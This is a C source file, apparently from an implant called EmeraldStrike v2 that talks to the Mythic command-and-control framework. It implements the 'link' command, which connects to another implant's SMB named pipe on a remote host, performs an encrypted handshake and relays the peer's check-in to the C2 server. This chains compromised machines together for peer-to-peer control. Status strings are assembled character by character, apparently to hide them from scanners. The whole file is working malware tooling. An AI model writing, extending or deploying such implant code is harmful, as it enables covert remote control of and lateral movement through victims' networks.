// EmeraldStrike v2 — src/commands/cmd_link.cc (P1b / B2: p2p-delegates)
//
// Port of v1-reference/src/commands/cmd_link.cc (v1-final), P1b trims:
//   * no TRACE calls (common.h no-ops them in v2 anyway);
//   * no DEBUG pipe-poll timeline / inner-UUID match probe (v1 debugging for
//     the stale-beacon + double-encryption hunts; the guards they verified
//     live in B1's smb.cc and below);
//   * decimal int formatting via a small helper instead of v1's inline
//     digit-assembly blocks (same wire strings on failure paths).
//
// Wire contract (docs/specs-v2/wire-contract.md §2.5, frozen):
//   LINK_ADD blob = action(0x05) | c2_type(0x00=smb) | link_id(4 BE slot)
//                    | len32 peer_uuid | len32 checkin_blob
//   queued via queue_pending_msg (core/main.cc) and drained into the next
//   get_tasking as TLV_TYPE_DELEGATES(0x1B).

#include "config.h"
#ifdef INCLUDE_CMD_LINK

#include "commands.h"
#include "crypto.h"
#include "tlv.h"
#include "transport_smb.h"

// BE u32 writer (main.cc's pack_be32 is static there; local copy here)
static void es_pack_be32(BYTE* out, DWORD val) {
    out[0] = (val >> 24) & 0xFF; out[1] = (val >> 16) & 0xFF;
    out[2] = (val >> 8) & 0xFF;  out[3] = val & 0xFF;
}

// Append a decimal DWORD to msg; returns the new write offset.
static int append_dword_dec(char* msg, int ml, DWORD val) {
    char digits[12] = {0};
    int di = 0;
    if (!val) digits[di++] = '0';
    while (val && di < 11) { digits[di++] = (char)('0' + (val % 10)); val /= 10; }
    while (di > 0 && ml < 90) msg[ml++] = digits[--di];
    return ml;
}

// link <host> <pipename>
// Connect as a CLIENT to a remote EmeraldStrike SMB beacon's named pipe,
// run the encrypted link handshake (B1: smb_link_connect/smb_link_handshake)
// and register the peer in the local LinkedPeers registry.
VOID cmd_link(PINSTANCE inst, PPARSER args, PPACKAGE response) {
    DWORD host_len = 0;
    DWORD pipe_len = 0;
    char* host = parser_string(args, &host_len);
    char* pipe = parser_string(args, &pipe_len);

    if (!host || host_len == 0 || !pipe || pipe_len == 0) {
        package_add_string(inst, response, XSTR("usage: link <host> <pipename>"));
        response->is_error = TRUE;
        return;
    }

    char hostbuf[256] = {0};
    char pipebuf[256] = {0};
    es_memcpy(hostbuf, (PVOID)host, host_len < sizeof(hostbuf) - 1 ? host_len : sizeof(hostbuf) - 1);
    es_memcpy(pipebuf, (PVOID)pipe, pipe_len < sizeof(pipebuf) - 1 ? pipe_len : sizeof(pipebuf) - 1);

    // Reuse an existing (inactive) slot for the same host+pipe, else take a new one.
    int slot = -1;
    for (int i = 0; i < ES_MAX_LINKED_PEERS; i++) {
        if (inst->LinkedPeers[i].active &&
            es_strcmp(inst->LinkedPeers[i].host, hostbuf) == 0 &&
            es_strcmp(inst->LinkedPeers[i].pipename, pipebuf) == 0) {
            package_add_string(inst, response, XSTR("Already linked to that peer"));
            return;
        }
        if (!inst->LinkedPeers[i].active && slot < 0)
            slot = i;
    }
    if (slot < 0) {
        package_add_string(inst, response, XSTR("Linked peer table full"));
        response->is_error = TRUE;
        return;
    }

    HANDLE h = INVALID_HANDLE_VALUE;
    if (!smb_link_connect(inst, hostbuf, pipebuf, &h)) {
        DWORD link_err = inst->Win32.GetLastError();
        static const char m1[] = {'F','a','i','l','e','d',' ','t','o',' ','c','o','n','n','e','c','t',' ','t','o',' ','r','e','m','o','t','e',' ','p','i','p','e',' ','(','e','r','r',' ',0};
        char msg[96] = {0};
        es_strcpy(msg, m1);
        int ml = es_strlen(msg);
        ml = append_dword_dec(msg, ml, link_err);
        // append handshake stage (0=connect-only failure)
        msg[ml++] = ' '; msg[ml++] = 'h'; msg[ml++] = 's'; msg[ml++] = '=';
        ml = append_dword_dec(msg, ml, smb_last_hs_stage());
        msg[ml] = 0;
        package_add_string(inst, response, msg);
        response->is_error = TRUE;
        return;
    }

    char peer_uuid[37] = {0};
    if (!smb_link_handshake(inst, h, peer_uuid, sizeof(peer_uuid))) {
        inst->Win32.CloseHandle(h);
        // stage: 1=send fail 2=no reply 3=decrypt fail 4=bad reply TLVs
        static const char m2[] = {'L','i','n','k',' ','h','a','n','d','s','h','a','k','e',' ','f','a','i','l','e','d',' ','s','t','a','g','e',' ',0};
        char msg[64] = {0};
        es_strcpy(msg, m2);
        int ml = es_strlen(msg);
        ml = append_dword_dec(msg, ml, smb_last_hs_stage());
        msg[ml] = 0;
        package_add_string(inst, response, msg);
        response->is_error = TRUE;
        return;
    }

    es_strcpy(inst->LinkedPeers[slot].host, hostbuf);
    es_strcpy(inst->LinkedPeers[slot].pipename, pipebuf);
    es_strcpy(inst->LinkedPeers[slot].uuid, peer_uuid);
    inst->LinkedPeers[slot].pipe = h;
    inst->LinkedPeers[slot].active = TRUE;
    inst->LinkedPeers[slot].checkin_sent = FALSE;
    inst->LinkedPeers[slot].delegate_checkin_b64 = NULL;
    inst->LinkedPeers[slot].delegate_checkin_b64_len = 0;
    inst->LinkedPeerCount++;

    // Request the peer's encrypted checkin blob so we can relay it as a
    // delegate (blueprint smb-p2p-delegate-flow.md). We send a minimal
    // "checkin" TLV frame encrypted with OUR payload AES key — which is also
    // the link session key the peer's server stored at handshake. The peer's
    // SMB server replies with base64(UUID + encrypt(checkin TLVs)) and does
    // NOT re-encrypt it under the link key (is_checkin guard, B1's smb.cc —
    // blueprint bug #3), so the raw reply IS the Mythic-format delegate
    // checkin blob.
    {
        // Minimal TLV frame: COMMAND("checkin") + TASKID("0")
        BYTE ci_frame[20] = {0};
        DWORD fp = 0;
        ci_frame[fp++] = TLV_TYPE_COMMAND;
        es_pack_be32(ci_frame + fp, 7); fp += 4;
        es_memcpy(ci_frame + fp, XSTR("checkin"), 7); fp += 7;
        ci_frame[fp++] = TLV_TYPE_TASKID;
        es_pack_be32(ci_frame + fp, 1); fp += 4;
        ci_frame[fp++] = '0';

        BYTE* enc_frame = NULL; DWORD enc_frame_len = 0;
        if (mythic_encrypt(inst, ci_frame, fp, &enc_frame, &enc_frame_len) && enc_frame) {
            smb_send_frame(inst, h, enc_frame, enc_frame_len);
            es_free(inst, enc_frame);
        } else {
            smb_send_frame(inst, h, ci_frame, fp);
        }

        BYTE* ci_resp = NULL; DWORD ci_resp_len = 0;
        smb_recv_frame(inst, h, &ci_resp, &ci_resp_len);
        if (ci_resp && ci_resp_len > 0) {
            // Raw base64(UUID + encrypt(checkin TLVs)) — Mythic-format for
            // Mythic's delegate processor; kept verbatim for the relay.
            inst->LinkedPeers[slot].delegate_checkin_b64 = ci_resp;
            inst->LinkedPeers[slot].delegate_checkin_b64_len = ci_resp_len;

            // ── Queue ACTION_LINK_ADD blob for Mythic ──
            // action(0x05) | c2_type(0x00=smb) | link_id(4 BE slot)
            // | len32 peer_uuid | len32 checkin_blob
            DWORD peer_uuid_len = es_strlen(peer_uuid);
            DWORD add_msg_len = 1 + 1 + 4 + 4 + peer_uuid_len + 4 + ci_resp_len;
            BYTE* add_msg = (BYTE*)es_malloc(inst, add_msg_len);
            if (add_msg) {
                DWORD ap = 0;
                add_msg[ap++] = LINK_ADD;
                add_msg[ap++] = 0x00;              // C2_PROFILE_SMB
                es_pack_be32(add_msg + ap, (DWORD)slot); ap += 4;   // link_id = slot index
                es_pack_be32(add_msg + ap, peer_uuid_len); ap += 4;
                es_memcpy(add_msg + ap, (PVOID)peer_uuid, peer_uuid_len); ap += peer_uuid_len;
                es_pack_be32(add_msg + ap, ci_resp_len); ap += 4;
                es_memcpy(add_msg + ap, ci_resp, ci_resp_len); ap += ci_resp_len;

                // Queue for the main loop — drains into build_get_tasking_msg
                // as TLV_TYPE_DELEGATES (core/main.cc).
                extern void queue_pending_msg(PINSTANCE, BYTE*, DWORD);
                queue_pending_msg(inst, add_msg, ap);
                inst->LinkedPeers[slot].checkin_sent = TRUE;
            }
        } else if (ci_resp) {
            es_free(inst, ci_resp);
        }
    }

    // Status output (always emit something).
    char msg[512] = {0};
    int ml = 0;
    static const char pre[] = {'L','i','n','k','e','d',':',' ','\\','\\',0};
    for (int i = 0; pre[i] && ml < 400; i++) msg[ml++] = pre[i];
    for (int i = 0; hostbuf[i] && ml < 400; i++) msg[ml++] = hostbuf[i];
    static const char mid[] = {'\\','p','i','p','e','\\',0};
    for (int i = 0; mid[i] && ml < 400; i++) msg[ml++] = mid[i];
    for (int i = 0; pipebuf[i] && ml < 400; i++) msg[ml++] = pipebuf[i];
    static const char tail[] = {' ','(','p','e','e','r',' ',0};
    for (int i = 0; tail[i] && ml < 400; i++) msg[ml++] = tail[i];
    for (int i = 0; peer_uuid[i] && ml < 400; i++) msg[ml++] = peer_uuid[i];
    msg[ml++] = ')';
    // delegate checkin status
    if (inst->LinkedPeers[slot].delegate_checkin_b64) {
        static const char cs[] = {' ','c','i','=',0};
        for (int i = 0; cs[i] && ml < 460; i++) msg[ml++] = cs[i];
        ml = append_dword_dec(msg, ml, inst->LinkedPeers[slot].delegate_checkin_b64_len);
        static const char ss_ok[] = {' ','s','e','n','t','=','O','K',0};
        static const char ss_fl[] = {' ','s','e','n','t','=','F','A','I','L',0};
        const char* ss = inst->LinkedPeers[slot].checkin_sent ? ss_ok : ss_fl;
        for (int i = 0; ss[i] && ml < 500; i++) msg[ml++] = ss[i];
    } else {
        static const char cs[] = {' ','c','i','=','N','O','N','E',0};
        for (int i = 0; cs[i] && ml < 460; i++) msg[ml++] = cs[i];
    }
    msg[ml] = 0;
    package_add_string(inst, response, msg);
}

#endif // INCLUDE_CMD_LINK